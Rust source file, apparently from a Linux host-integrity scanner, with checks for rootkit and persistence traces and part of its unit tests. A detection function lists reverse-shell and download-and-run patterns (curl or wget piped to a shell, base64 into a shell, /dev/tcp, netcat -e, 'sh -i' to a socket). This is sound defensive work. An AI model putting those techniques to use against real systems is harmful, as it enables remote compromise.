//! System files and processes: odd files in /dev, hidden names in system
//! directories, world-writable and SUID files, preloaded libraries, kernel
//! taint and modules, promiscuous interfaces, deleted running binaries and
//! startup files.

use std::collections::BTreeSet;
use std::fs;
use std::os::unix::fs::{MetadataExt, PermissionsExt};

use crate::baseline;
use crate::check::{Category, Check, Outcome, Severity};
use crate::context::Context;
use crate::procfs;
use crate::util;

pub fn checks() -> Vec<Check> {
    vec![
        Check::new(
            "dev-files",
            Category::System,
            Severity::Medium,
            "No regular files or directories of files hidden in /dev",
            "/dev holds device nodes, not regular files. Look at what wrote each file \
             (its contents, owner and time) and remove it if nothing legitimate did.",
            dev_files,
        ),
        Check::new(
            "hidden-files",
            Category::System,
            Severity::Medium,
            "No hidden (dot) files or directories in system directories",
            "Rootkits and droppers often keep their files under dot names in /, /usr, \
             /lib or /etc. Look at each one; add the ones that belong to installed \
             software to system.allow_paths.",
            hidden_files,
        ),
        Check::new(
            "world-writable",
            Category::System,
            Severity::High,
            "No world-writable files or directories in system paths",
            "Remove the write permission for others (chmod o-w) or set the sticky bit \
             on shared directories; anyone can replace a world-writable binary or config.",
            world_writable,
        ),
        Check::new(
            "suid-files",
            Category::System,
            Severity::High,
            "SUID/SGID files match the baseline, none owned by root in temp dirs",
            "Find out where each new SUID/SGID file comes from (dpkg -S, rpm -qf). Remove \
             the bit (chmod u-s,g-s) from files that do not need it and delete planted \
             ones. Record a new baseline after an expected change.",
            suid_files,
        ),
        Check::new(
            "ld-preload",
            Category::System,
            Severity::High,
            "No libraries preloaded through /etc/ld.so.preload or LD_PRELOAD",
            "Userland rootkits load through /etc/ld.so.preload. Check the libraries it \
             names against the package manager; empty the file if nothing installed \
             needs it. Look at what sets LD_PRELOAD for the listed processes.",
            ld_preload,
        ),
        Check::new(
            "kernel-taint",
            Category::System,
            Severity::Medium,
            "The kernel is not tainted by forced, out-of-tree or unsigned modules",
            "Find the module behind the taint (dmesg, /sys/module/*/taint). Out-of-tree \
             drivers such as DKMS modules taint the kernel too; allow their letters in \
             system.allow_taint once known.",
            kernel_taint,
        ),
        Check::new(
            "unknown-modules",
            Category::System,
            Severity::High,
            "Every loaded kernel module has a file under /lib/modules",
            "A module loaded from outside the running kernel's module tree did not come \
             from a package. Find where it was loaded from and what loads it.",
            unknown_modules,
        ),
        Check::new(
            "promisc",
            Category::System,
            Severity::Medium,
            "No network interface is in promiscuous mode",
            "A sniffer puts the interface in promiscuous mode. Find the process with a \
             packet socket on it (ss -0p) and stop it unless it is expected (tcpdump, \
             an IDS, a bridge).",
            promisc,
        ),
        Check::new(
            "deleted-exe",
            Category::System,
            Severity::Medium,
            "No process runs from a deleted executable or from a temporary directory",
            "A program that deleted itself after starting, or runs from /tmp or /dev/shm, \
             is typical of malware. After a package upgrade restart the service instead. \
             Copy /proc/PID/exe for analysis before killing an unknown process.",
            deleted_exe,
        ),
        Check::new(
            "deleted-maps",
            Category::System,
            Severity::Medium,
            "No process runs code from memfd or deleted files outside system paths",
            "Executable mappings of memfd or deleted files outside /usr and /lib are \
             how fileless malware runs. Inspect the process (/proc/PID/maps, exe, cmdline) \
             and add known JIT users to system.allow_memfd.",
            deleted_maps,
        ),
        Check::new(
            "startup-recent",
            Category::System,
            Severity::Low,
            "No cron jobs, systemd units or rc files changed recently",
            "Review each recently changed startup file. Persistence is usually added \
             through cron, systemd units, rc.local or profile scripts.",
            startup_recent,
        ),
        Check::new(
            "startup-content",
            Category::System,
            Severity::High,
            "Startup files do not download and run code or open reverse shells",
            "A cron job or startup script that pipes a download into a shell, decodes \
             base64 into a shell or connects to /dev/tcp is a common persistence trick. \
             Remove the entry and find out how it got there.",
            startup_content,
        ),
    ]
}

fn allowed(ctx: &Context, builtin: &[&str], path: &str) -> bool {
    ctx.config.allowed(path)
        || builtin
            .iter()
            .any(|p| *p == path || util::glob_match(p, path))
}

const DEV_ALLOW: &[&str] = &[
    "/dev/MAKEDEV",
    "/dev/termination-log",
    "/dev/.udev/*",
    "/dev/.initramfs*",
    "/dev/.lxc/*",
];

fn dev_files(ctx: &Context) -> Outcome {
    let Some(dev) = ctx.canonical("/dev") else {
        return Outcome::skip("no /dev");
    };
    let mut bad = Vec::new();
    let skip = ["/dev/shm", "/dev/mqueue", "/dev/hugepages", "/dev/pts"];
    let mut n = 0;
    let mut dirs = vec![dev];
    while let Some(d) = dirs.pop() {
        let Ok(names) = util::list_dir(&ctx.path(&d)) else {
            continue;
        };
        for name in names {
            let v = util::vjoin(&d, &name);
            let Ok(md) = fs::symlink_metadata(ctx.path_nofollow(&v)) else {
                continue;
            };
            n += 1;
            if md.is_dir() {
                if !skip.contains(&v.as_str()) && v.matches('/').count() < 6 {
                    dirs.push(v);
                }
            } else if md.is_file() && !allowed(ctx, DEV_ALLOW, &v) {
                bad.push(format!("{v} ({} bytes)", md.len()));
            }
        }
    }
    bad.sort();
    Outcome::from_list(
        bad,
        "regular files in /dev",
        &format!("{n} entries in /dev, no regular files"),
    )
}

/// Dot names that ship with common distributions.
const HIDDEN_ALLOW: &[&str] = &[
    "/.dockerenv",
    "/.autorelabel",
    "/.readahead",
    "/.snapshots",
    "/etc/.pwd.lock",
    "/etc/.updated",
    "/etc/.etckeeper",
    "/etc/.git",
    "/etc/.gitignore",
    "/etc/.java",
    "/etc/.resolv.conf.systemd-resolved.bak",
    "/var/.updated",
    "/usr/lib/.build-id",
    "/usr/share/.mono",
    "/dev/.udev",
    "/dev/.initramfs",
    "/dev/.lxc",
    "/dev/.lxd-mounts",
    "/dev/.mdadm",
    "/boot/.*.hmac",
    "/usr/bin/.*.hmac",
    "/usr/sbin/.*.hmac",
    "/usr/lib/.*.hmac",
    "/usr/lib64/.*.hmac",
];

fn hidden_files(ctx: &Context) -> Outcome {
    let mut bad = Vec::new();
    let mut seen = BTreeSet::new();
    let mut looked = 0;
    for d in &ctx.config.system.hidden_dirs {
        let Some(d) = ctx.canonical(d) else {
            continue;
        };
        if !seen.insert(d.clone()) {
            continue;
        }
        let Ok(names) = util::list_dir(&ctx.path(&d)) else {
            continue;
        };
        looked += 1;
        for name in names.into_iter().filter(|n| n.starts_with('.')) {
            let v = util::vjoin(&d, &name);
            if allowed(ctx, HIDDEN_ALLOW, &v) {
                continue;
            }
            let kind = match fs::symlink_metadata(ctx.path_nofollow(&v)) {
                Ok(m) if m.is_dir() => "directory",
                Ok(m) if m.file_type().is_symlink() => "link",
                _ => "file",
            };
            bad.push(format!("{v} ({kind})"));
        }
    }
    Outcome::from_list(
        bad,
        "hidden files or directories in system directories",
        &format!("no unexpected dot names in {looked} system directories"),
    )
}

fn world_writable(ctx: &Context) -> Outcome {
    let mut bad = Vec::new();
    let mut seen = BTreeSet::new();
    let mut n = 0u64;
    for d in &ctx.config.system.world_writable_dirs {
        let Some(d) = ctx.canonical(d) else {
            continue;
        };
        if !seen.insert(d.clone()) {
            continue;
        }
        baseline::walk(ctx, &d, 20, &mut |v, md| {
            n += 1;
            let mode = md.permissions().mode();
            if md.file_type().is_symlink() || mode & 0o002 == 0 {
                return;
            }
            if md.is_dir() && mode & 0o1000 != 0 {
                return;
            }
            if !ctx.config.allowed(v) {
                bad.push(format!("{v} ({})", util::mode_octal(mode)));
            }
        });
    }
    Outcome::from_list(
        bad,
        "world-writable files in system paths",
        &format!("{n} entries checked, none world-writable"),
    )
}

/// Temporary and home directories, where no root SUID/SGID file belongs.
const SUID_NEVER: &[&str] = &["/tmp", "/var/tmp", "/dev/shm", "/home"];

fn suid_files(ctx: &Context) -> Outcome {
    let now = baseline::suid_files(ctx);
    let mut bad: Vec<String> = now
        .iter()
        .filter(|(p, e)| {
            (e.uid == 0 || e.gid == 0) && SUID_NEVER.iter().any(|d| p.starts_with(&format!("{d}/")))
        })
        .map(|(p, e)| format!("in a temporary or home directory: {p} ({})", e.mode))
        .collect();
    let inventory: Vec<String> = now
        .iter()
        .map(|(p, e)| format!("{p} {} {}:{}", e.mode, e.uid, e.gid))
        .collect();
    match baseline::load(&ctx.state) {
        Ok(b) => {
            bad.extend(baseline::compare_suid(&b.suid, &now));
            if bad.is_empty() {
                Outcome::ok(format!("{} SUID/SGID files match the baseline", now.len()))
                    .with(inventory)
            } else {
                Outcome::warn("SUID/SGID files differ from the baseline", bad)
            }
        }
        Err(_) if bad.is_empty() => Outcome::ok(format!(
            "{} SUID/SGID files, none in temporary or home directories (no baseline to compare)",
            now.len()
        ))
        .with(inventory),
        Err(_) => Outcome::warn("SUID/SGID files in temporary or home directories", bad),
    }
}

fn ld_preload(ctx: &Context) -> Outcome {
    let mut bad = Vec::new();
    match fs::read_to_string(ctx.path("/etc/ld.so.preload")) {
        Ok(t) => {
            for l in t.lines().map(util::strip_comment).filter(|l| !l.is_empty()) {
                for lib in l.split([' ', ':']).filter(|s| !s.is_empty()) {
                    bad.push(format!("/etc/ld.so.preload: {lib}"));
                }
            }
        }
        Err(e) if e.kind() != std::io::ErrorKind::NotFound => {
            bad.push(format!(
                "/etc/ld.so.preload exists but is unreadable ({})",
                util::why(&e)
            ));
        }
        Err(_) => {}
    }
    let mut unreadable = 0;
    if ctx.live
        && let Some(v) = std::env::var_os("LD_PRELOAD")
    {
        bad.push(format!(
            "LD_PRELOAD of this process: {}",
            v.to_string_lossy()
        ));
    }
    if let Some(proc) = &ctx.proc {
        let me = std::process::id();
        for pid in procfs::pids(proc) {
            if ctx.live && pid == me {
                continue;
            }
            match fs::read(proc.join(pid.to_string()).join("environ")) {
                Ok(env) => {
                    for var in env.split(|b| *b == 0) {
                        if let Some(v) = var.strip_prefix(b"LD_PRELOAD=")
                            && !v.is_empty()
                            && !preload_allowed(ctx, &String::from_utf8_lossy(v))
                        {
                            bad.push(format!(
                                "PID {pid} ({}): LD_PRELOAD={}",
                                procfs::comm(proc, pid),
                                String::from_utf8_lossy(v)
                            ));
                        }
                    }
                }
                Err(e) if util::denied(&e) => unreadable += 1,
                Err(_) => {}
            }
        }
    }
    let note = if unreadable > 0 {
        format!(" ({unreadable} processes of other users not readable; run as root)")
    } else {
        String::new()
    };
    Outcome::from_list(
        bad,
        format!("preloaded libraries found{note}"),
        &format!("no /etc/ld.so.preload and no LD_PRELOAD in readable processes{note}"),
    )
}

/// LD_PRELOAD values of well-known programs: Firefox starts its content
/// processes with its own sandbox library.
const PRELOAD_ALLOW: &[&str] = &["libmozsandbox.so"];

fn preload_allowed(ctx: &Context, v: &str) -> bool {
    v.split([' ', ':']).filter(|s| !s.is_empty()).all(|lib| {
        PRELOAD_ALLOW.contains(&lib)
            || ctx
                .config
                .system
                .allow_preload
                .iter()
                .any(|a| a == lib || util::glob_match(a, lib))
    })
}

/// Taint flags from the kernel's documentation (tainted-kernels.rst).
pub const TAINT: &[(char, &str)] = &[
    ('P', "proprietary module loaded"),
    ('F', "module force loaded"),
    ('S', "SMP with CPUs not designed for SMP"),
    ('R', "module force unloaded"),
    ('M', "machine check exception"),
    ('B', "bad page referenced"),
    ('U', "taint requested by userspace"),
    ('D', "kernel died recently (oops or BUG)"),
    ('A', "ACPI table overridden"),
    ('W', "kernel issued a warning"),
    ('C', "staging driver loaded"),
    ('I', "firmware bug workaround applied"),
    ('O', "out-of-tree module loaded"),
    ('E', "unsigned module loaded"),
    ('L', "soft lockup occurred"),
    ('K', "kernel live patched"),
    ('X', "auxiliary taint"),
    ('T', "built with struct randomization plugin"),
    ('N', "in-kernel test run"),
];

/// The taint letters set in a /proc/sys/kernel/tainted value.
pub fn taint_letters(v: u64) -> Vec<(char, &'static str)> {
    TAINT
        .iter()
        .enumerate()
        .filter(|(i, _)| v & (1 << i) != 0)
        .map(|(_, t)| *t)
        .collect()
}

fn kernel_taint(ctx: &Context) -> Outcome {
    let Some(p) = ctx.proc_path("sys/kernel/tainted") else {
        return Outcome::skip("needs /proc (the running system)");
    };
    let v = match fs::read_to_string(&p) {
        Ok(s) => match s.trim().parse::<u64>() {
            Ok(v) => v,
            Err(_) => return Outcome::skip("unreadable value in /proc/sys/kernel/tainted"),
        },
        Err(e) => return Outcome::skip(format!("/proc/sys/kernel/tainted: {}", util::why(&e))),
    };
    let letters = taint_letters(v);
    let all: Vec<String> = letters.iter().map(|(c, d)| format!("{c}: {d}")).collect();
    let bad = letters.iter().any(|(c, _)| {
        matches!(c, 'F' | 'R' | 'O' | 'E') && !ctx.config.system.allow_taint.contains(*c)
    });
    if bad {
        Outcome::warn(format!("kernel taint value {v}"), all)
    } else if v == 0 {
        Outcome::ok("kernel is not tainted")
    } else {
        Outcome::ok(format!("kernel taint value {v}, no module taint")).with(all)
    }
}

fn unknown_modules(ctx: &Context) -> Outcome {
    let Some(proc) = &ctx.proc else {
        return Outcome::skip("needs /proc (the running system)");
    };
    let Ok(text) = fs::read_to_string(proc.join("modules")) else {
        return Outcome::skip("no /proc/modules (kernel without module support)");
    };
    let release = fs::read_to_string(proc.join("sys/kernel/osrelease"))
        .map(|s| s.trim().to_string())
        .unwrap_or_default();
    let mut files = BTreeSet::new();
    let mut found_dir = None;
    for base in ["/lib/modules", "/usr/lib/modules"] {
        let d = format!("{base}/{release}");
        if !release.is_empty() && ctx.path(&d).is_dir() {
            files.extend(super::rootkit::module_files(ctx, &d));
            found_dir.get_or_insert(d);
        }
    }
    let Some(dir) = found_dir else {
        return Outcome::skip(format!("no module tree for kernel {release}"));
    };
    let loaded = procfs::modules(&text);
    let bad: Vec<String> = loaded
        .iter()
        .filter(|m| !files.contains(&procfs::module_name(m)))
        .map(|m| format!("{m} is loaded but has no file under {dir}"))
        .collect();
    Outcome::from_list(
        bad,
        "loaded modules without a module file",
        &format!(
            "all {} loaded modules have a file under {dir}",
            loaded.len()
        ),
    )
}

fn promisc(ctx: &Context) -> Outcome {
    let Some(net) = ctx.sys_path("class/net") else {
        return Outcome::skip("needs /sys (the running system)");
    };
    let Ok(names) = util::list_dir(&net) else {
        return Outcome::skip("no /sys/class/net");
    };
    let mut bad = Vec::new();
    for n in &names {
        let flags = fs::read_to_string(net.join(n).join("flags")).unwrap_or_default();
        let v = u32::from_str_radix(flags.trim().trim_start_matches("0x"), 16).unwrap_or(0);
        if v & 0x100 != 0 {
            bad.push(format!("{n} (flags {})", flags.trim()));
        }
    }
    Outcome::from_list(
        bad,
        "interfaces in promiscuous mode",
        &format!("none of {} interfaces is promiscuous", names.len()),
    )
}

const TEMP_DIRS: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/"];

fn deleted_exe(ctx: &Context) -> Outcome {
    let Some(proc) = &ctx.proc else {
        return Outcome::skip("needs /proc (the running system)");
    };
    let mut bad = Vec::new();
    let mut unreadable = 0;
    let mut n = 0;
    for pid in procfs::pids(proc) {
        let exe = match fs::read_link(proc.join(pid.to_string()).join("exe")) {
            Ok(p) => p.to_string_lossy().into_owned(),
            Err(e) if util::denied(&e) => {
                unreadable += 1;
                continue;
            }
            Err(_) => continue,
        };
        n += 1;
        let comm = procfs::comm(proc, pid);
        if exe.ends_with(" (deleted)") {
            bad.push(format!("PID {pid} ({comm}) runs deleted {exe}"));
        } else if TEMP_DIRS.iter().any(|d| exe.starts_with(d)) {
            bad.push(format!("PID {pid} ({comm}) runs from {exe}"));
        }
    }
    let note = if unreadable > 0 {
        format!(" ({unreadable} processes of other users not readable; run as root)")
    } else {
        String::new()
    };
    Outcome::from_list(
        bad,
        format!("processes run deleted or temporary executables{note}"),
        &format!("{n} processes checked{note}"),
    )
}

const SYSTEM_PREFIXES: &[&str] = &[
    "/usr/", "/lib/", "/lib64/", "/lib32/", "/bin/", "/sbin/", "/opt/",
];

/// Suspicious executable mappings in one /proc/PID/maps text, and the
/// number of deleted system files mapped (left after upgrades).
pub fn scan_maps(maps: &str, exe: &str, allow_memfd: &[String]) -> (Vec<String>, usize) {
    let mut bad = BTreeSet::new();
    let mut upgraded = 0;
    for l in maps.lines() {
        let mut f = l.splitn(6, char::is_whitespace);
        let perms = f.nth(1).unwrap_or("");
        let path = l.splitn(6, char::is_whitespace).nth(5).unwrap_or("").trim();
        if !perms.contains('x') || path.is_empty() {
            continue;
        }
        if let Some(name) = path.strip_prefix("/memfd:") {
            let name = name.trim_end_matches(" (deleted)");
            if !allow_memfd
                .iter()
                .any(|a| a == name || util::glob_match(a, name))
            {
                bad.insert(format!("memfd:{name}"));
            }
        } else if let Some(p) = path.strip_suffix(" (deleted)") {
            if path == exe {
                // The program itself: deleted-exe reports it.
                continue;
            }
            if SYSTEM_PREFIXES.iter().any(|s| p.starts_with(s)) {
                upgraded += 1;
            } else {
                bad.insert(format!("{p} (deleted)"));
            }
        }
    }
    (bad.into_iter().collect(), upgraded)
}

fn deleted_maps(ctx: &Context) -> Outcome {
    let Some(proc) = &ctx.proc else {
        return Outcome::skip("needs /proc (the running system)");
    };
    let mut bad = Vec::new();
    let mut unreadable = 0;
    let mut stale = 0;
    for pid in procfs::pids(proc) {
        let maps = match fs::read_to_string(proc.join(pid.to_string()).join("maps")) {
            Ok(m) => m,
            Err(e) if util::denied(&e) => {
                unreadable += 1;
                continue;
            }
            Err(_) => continue,
        };
        if maps.is_empty() {
            continue;
        }
        let exe = fs::read_link(proc.join(pid.to_string()).join("exe"))
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_default();
        let (b, up) = scan_maps(&maps, &exe, &ctx.config.system.allow_memfd);
        if up > 0 {
            stale += 1;
        }
        for m in b {
            bad.push(format!("PID {pid} ({}): {m}", procfs::comm(proc, pid)));
        }
    }
    let mut note = String::new();
    if stale > 0 {
        note.push_str(&format!(
            "; {stale} processes still map deleted system libraries (restart them after upgrades)"
        ));
    }
    if unreadable > 0 {
        note.push_str(&format!(
            "; {unreadable} processes not readable (run as root)"
        ));
    }
    Outcome::from_list(
        bad,
        format!("executable memory-only or deleted mappings{note}"),
        &format!("no memfd or deleted executable mappings outside system paths{note}"),
    )
}

/// Files and directories programs start from: cron, systemd units, init
/// scripts, rc files, shell profiles, udev rules and module lists.
pub const STARTUP: &[&str] = &[
    "/etc/crontab",
    "/etc/cron.d",
    "/etc/cron.hourly",
    "/etc/cron.daily",
    "/etc/cron.weekly",
    "/etc/cron.monthly",
    "/etc/anacrontab",
    "/var/spool/cron",
    "/etc/systemd/system",
    "/etc/systemd/user",
    "/etc/init.d",
    "/etc/rc.local",
    "/etc/rc.d/rc.local",
    "/etc/profile",
    "/etc/profile.d",
    "/etc/bash.bashrc",
    "/etc/bashrc",
    "/etc/environment",
    "/etc/xdg/autostart",
    "/etc/udev/rules.d",
    "/etc/modules",
    "/etc/modules-load.d",
    "/etc/ld.so.preload",
];

/// Regular files of the startup set, as (virtual path, metadata), and the
/// number of directories that could not be read.
fn startup_files(ctx: &Context) -> (Vec<(String, fs::Metadata)>, Vec<String>) {
    let mut out = Vec::new();
    let mut denied = Vec::new();
    for s in STARTUP {
        let real = ctx.path(s);
        let Ok(md) = fs::metadata(&real) else {
            continue;
        };
        if md.is_file() {
            out.push((s.to_string(), md));
        } else if md.is_dir() {
            if let Err(e) = fs::read_dir(&real)
                && util::denied(&e)
            {
                denied.push(s.to_string());
            }
            baseline::walk(ctx, s, 3, &mut |v, md| {
                if md.is_file() {
                    out.push((v.to_string(), md.clone()));
                } else if md.is_dir() && fs::read_dir(ctx.path(v)).is_err_and(|e| util::denied(&e))
                {
                    denied.push(v.to_string());
                }
            });
        }
    }
    (out, denied)
}

fn denied_note(denied: &[String]) -> String {
    if denied.is_empty() {
        String::new()
    } else {
        format!(" ({} not readable: {})", denied.len(), denied.join(", "))
    }
}

/// When a file last changed. On the running system the inode change time
/// counts too, since `touch -d` cannot set it back; in an image it is the
/// time the image was unpacked, so only the modification time is used.
fn changed(ctx: &Context, md: &fs::Metadata) -> i64 {
    if ctx.live {
        md.mtime().max(md.ctime())
    } else {
        md.mtime()
    }
}

fn startup_recent(ctx: &Context) -> Outcome {
    let (files, denied) = startup_files(ctx);
    let days = ctx.config.system.recent_days as i64;
    let since = ctx.now - days * 86_400;
    let mut recent: Vec<(i64, String)> = files
        .iter()
        .filter(|(_, md)| changed(ctx, md) >= since)
        .map(|(v, md)| {
            let t = changed(ctx, md);
            (t, format!("{v} (changed {})", util::rfc3339(t)))
        })
        .collect();
    recent.sort();
    recent.reverse();
    let note = denied_note(&denied);
    Outcome::from_list(
        recent.into_iter().map(|(_, s)| s).collect(),
        format!("startup files changed in the last {days} days{note}"),
        &format!(
            "{} startup files, none changed in the last {days} days{note}",
            files.len()
        ),
    )
}

/// Patterns of downloaded or encoded code run by a shell, and reverse
/// shells, matched on a lower-cased line without comments.
pub fn suspicious_line(line: &str) -> Option<&'static str> {
    let l = line.to_lowercase();
    let piped_to_shell = |l: &str| {
        l.split('|').skip(1).any(|seg| {
            let w = seg.split_whitespace().next().unwrap_or("");
            let w = w.rsplit('/').next().unwrap_or(w);
            matches!(
                w,
                "sh" | "bash" | "dash" | "zsh" | "ksh" | "python" | "python3" | "perl"
            )
        })
    };
    let fetch = l.contains("curl ") || l.contains("wget ") || l.contains("fetch ");
    if fetch && piped_to_shell(&l) {
        return Some("download piped into a shell");
    }
    if (l.contains("base64 -d") || l.contains("base64 --decode")) && piped_to_shell(&l) {
        return Some("base64 decoded into a shell");
    }
    if l.contains("/dev/tcp/") || l.contains("/dev/udp/") {
        return Some("bash network redirection (/dev/tcp)");
    }
    let nc = l.split_whitespace().any(|w| {
        let w = w.rsplit('/').next().unwrap_or(w);
        matches!(w, "nc" | "ncat" | "netcat")
    });
    if nc && (l.contains(" -e ") || l.contains(" -c ")) {
        return Some("netcat running a program");
    }
    if l.contains("socket.socket(") && l.contains("subprocess") {
        return Some("scripted reverse shell");
    }
    if l.contains("sh -i") && l.contains(">&") {
        return Some("interactive shell redirected to a socket");
    }
    None
}

fn startup_content(ctx: &Context) -> Outcome {
    let (files, denied) = startup_files(ctx);
    let mut bad = Vec::new();
    for (v, md) in &files {
        if md.len() > 1 << 20 {
            continue;
        }
        let Ok(text) = util::read_lossy(&ctx.path(v)) else {
            continue;
        };
        for (i, line) in text.lines().enumerate() {
            let l = line.trim_start();
            if l.starts_with('#') {
                continue;
            }
            if let Some(why) = suspicious_line(l) {
                bad.push(format!("{v}:{}: {why}", i + 1));
            }
        }
    }
    let note = denied_note(&denied);
    Outcome::from_list(
        bad,
        format!("startup files run downloaded or encoded code{note}"),
        &format!("{} startup files checked{note}", files.len()),
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::check::Status;
    use crate::config::Config;
    use std::os::unix::fs::symlink;
    use std::path::Path;
    use std::time::{Duration, SystemTime};

    fn ctx(r: &Path) -> Context {
        Context::new(r, Config::default())
    }

    #[test]
    fn dev() {
        let dir = tempfile::tempdir().unwrap();
        let r = dir.path();
        assert_eq!(dev_files(&ctx(r)).status, Status::Skipped);
        fs::create_dir_all(r.join("dev/shm")).unwrap();
        fs::create_dir_all(r.join("dev/.udev")).unwrap();
        fs::create_dir_all(r.join("dev/net")).unwrap();
        fs::write(r.join("dev/shm/pulse"), "").unwrap();
        fs::write(r.join("dev/.udev/db"), "").unwrap();
        fs::write(r.join("dev/MAKEDEV"), "").unwrap();
        symlink("/proc/self/fd", r.join("dev/fd")).unwrap();
        assert_eq!(dev_files(&ctx(r)).status, Status::Ok);
        fs::write(r.join("dev/net/.x"), "abc").unwrap();
        let o = dev_files(&ctx(r));
        assert_eq!(o.details, ["/dev/net/.x (3 bytes)"]);
    }

    #[test]
    fn hidden() {
        let dir = tempfile::tempdir().unwrap();
        let r = dir.path();
        fs::create_dir_all(r.join("usr/lib/.build-id")).unwrap();
        fs::create_dir_all(r.join("etc")).unwrap();
        fs::write(r.join("etc/.pwd.lock"), "").unwrap();
        symlink("usr/lib", r.join("lib")).unwrap();
        assert_eq!(hidden_files(&ctx(r)).status, Status::Ok);
        fs::create_dir_all(r.join("usr/lib/.x")).unwrap();
        fs::write(r.join("etc/.secret"), "").unwrap();
        symlink("x", r.join(".l")).unwrap();
        let o = hidden_files(&ctx(r));
        assert_eq!(
            o.details,
            [
                "/.l (link)",
                "/usr/lib/.x (directory)",
                "/etc/.secret (file)"
            ]
        );
        let mut c = Config::default();
        c.system.allow_paths = vec!["/etc/.secret".into(), "/.l".into(), "/usr/lib/.*".into()];
        assert_eq!(hidden_files(&Context::new(r, c)).status, Status::Ok);
    }

    #[test]
    fn writable() {
        let dir = tempfile::tempdir().unwrap();
        let r = dir.path();
        fs::create_dir_all(r.join("etc/shared")).unwrap();
        fs::create_dir_all(r.join("usr/bin")).unwrap();
        fs::write(r.join("usr/bin/ls"), "").unwrap();
        fs::set_permissions(r.join("etc/shared"), fs::Permissions::from_mode(0o1777)).unwrap();
        assert_eq!(world_writable(&ctx(r)).status, Status::Ok);
        fs::set_permissions(r.join("usr/bin/ls"), fs::Permissions::from_mode(0o777)).unwrap();
        let o = world_writable(&ctx(r));
        assert_eq!(o.details, ["/usr/bin/ls (0777)"]);
    }

    #[test]
    fn suid() {
        let dir = tempfile::tempdir().unwrap();
        let r = dir.path();
        fs::create_dir_all(r.join("usr/bin")).unwrap();
        fs::create_dir_all(r.join("tmp")).unwrap();
        fs::write(r.join("usr/bin/su"), "").unwrap();
        fs::set_permissions(r.join("usr/bin/su"), fs::Permissions::from_mode(0o4755)).unwrap();
        let mut c = Config::default();
        c.baseline.state = r.join("state.json").to_string_lossy().into_owned();
        let cx = Context::new(r, c.clone());
        let o = suid_files(&cx);
        assert_eq!(o.status, Status::Ok);
        assert!(o.message.contains("no baseline"));
        assert_eq!(
            o.details,
            ["/usr/bin/su 4755 ".to_string()
                + &format!(
                    "{}:{}",
                    fs::metadata(r.join("usr/bin/su")).unwrap().uid(),
                    fs::metadata(r.join("usr/bin/su")).unwrap().gid()
                )]
        );
        baseline::save(&baseline::record(&cx), &cx.state).unwrap();
        assert_eq!(suid_files(&cx).status, Status::Ok);
        fs::write(r.join("tmp/sh"), "").unwrap();
        fs::set_permissions(r.join("tmp/sh"), fs::Permissions::from_mode(0o4755)).unwrap();
        let o = suid_files(&cx);
        assert_eq!(o.status, Status::Warning);
        assert_eq!(o.details.len(), 1);
        assert!(o.details[0].starts_with("new: /tmp/sh"));
        fs::remove_file(&cx.state).unwrap();
        // Owned by the test user, not root: not reported without a baseline.
        assert_eq!(suid_files(&cx).status, Status::Ok);
    }

    #[test]
    fn preload() {
        let dir = tempfile::tempdir().unwrap();
        let r = dir.path();
        fs::create_dir_all(r.join("etc")).unwrap();
        assert_eq!(ld_preload(&ctx(r)).status, Status::Ok);
        fs::write(
            r.join("etc/ld.so.preload"),
            "# comment\n/lib/libevil.so /lib/x.so\n",
        )
        .unwrap();
        fs::create_dir_all(r.join("proc/77")).unwrap();
        fs::write(r.join("proc/77/environ"), b"A=1\0LD_PRELOAD=/tmp/h.so\0").unwrap();
        fs::write(r.join("proc/77/comm"), "sshd\n").unwrap();
        fs::create_dir_all(r.join("proc/78")).unwrap();
        fs::write(r.join("proc/78/environ"), b"LD_PRELOAD=libmozsandbox.so\0").unwrap();
        fs::create_dir_all(r.join("proc/79")).unwrap();
        fs::write(
            r.join("proc/79/environ"),
            b"LD_PRELOAD=libgtk3-nocsd.so.0\0",
        )
        .unwrap();
        let o = ld_preload(&ctx(r));
        assert_eq!(
            o.details,
            [
                "/etc/ld.so.preload: /lib/libevil.so",
                "/etc/ld.so.preload: /lib/x.so",
                "PID 77 (sshd): LD_PRELOAD=/tmp/h.so",
                "PID 79 (?): LD_PRELOAD=libgtk3-nocsd.so.0"
            ]
        );
        let mut c = Config::default();
        c.system.allow_preload = vec!["libgtk3-nocsd*".into()];
        assert_eq!(ld_preload(&Context::new(r, c)).details.len(), 3);
    }

    #[test]
    fn taint() {
        let dir = tempfile::tempdir().unwrap();
        let r = dir.path();
        assert_eq!(kernel_taint(&ctx(r)).status, Status::Skipped);
        fs::create_dir_all(r.join("proc/sys/kernel")).unwrap();
        assert_eq!(kernel_taint(&ctx(r)).status, Status::Skipped);
        fs::write(r.join("proc/sys/kernel/tainted"), "x\n").unwrap();
        assert_eq!(kernel_taint(&ctx(r)).status, Status::Skipped);
        fs::write(r.join("proc/sys/kernel/tainted"), "0\n").unwrap();
        assert_eq!(kernel_taint(&ctx(r)).status, Status::Ok);
        fs::write(r.join("proc/sys/kernel/tainted"), "512\n").unwrap();
        let o = kernel_taint(&ctx(r));
        assert_eq!(o.status, Status::Ok);
        assert_eq!(o.details, ["W: kernel issued a warning"]);
        fs::write(r.join("proc/sys/kernel/tainted"), "12288\n").unwrap();
        let o = kernel_taint(&ctx(r));
        assert_eq!(o.status, Status::Warning);
        assert_eq!(
            o.details,
            ["O: out-of-tree module loaded", "E: unsigned module loaded"]
        );
        let mut c = Config::default();
        c.system.allow_taint = "OE".into();
        assert_eq!(kernel_taint(&Context::new(r, c)).status, Status::Ok);
    }

    #[test]
    fn modules_on_disk() {
        let dir = tempfile::tempdir().unwrap();
        let r = dir.path();
        assert_eq!(unknown_modules(&ctx(r)).status, Status::Skipped);
        fs::create_dir_all(r.join("proc/sys/kernel")).unwrap();
        assert_eq!(unknown_modules(&ctx(r)).status, Status::Skipped);
        fs::write(r.join("proc/sys/kernel/osrelease"), "6.1.0-test\n").unwrap();
        fs::write(
            r.join("proc/modules"),
            "ext4 1 0 - Live 0x0\nsnd_hda 1 0 - Live 0x0\nrootme 1 0 - Live 0x0\n",
        )
        .unwrap();
        assert_eq!(unknown_modules(&ctx(r)).status, Status::Skipped);
        fs::create_dir_all(r.join("usr/lib/modules/6.1.0-test/kernel")).unwrap();
        symlink("usr/lib", r.join("lib")).unwrap();
        fs::write(r.join("usr/lib/modules/6.1.0-test/kernel/ext4.ko.zst"), "").unwrap();
        fs::write(r.join("usr/lib/modules/6.1.0-test/kernel/snd-hda.ko"), "").unwrap();
        let o = unknown_modules(&ctx(r));
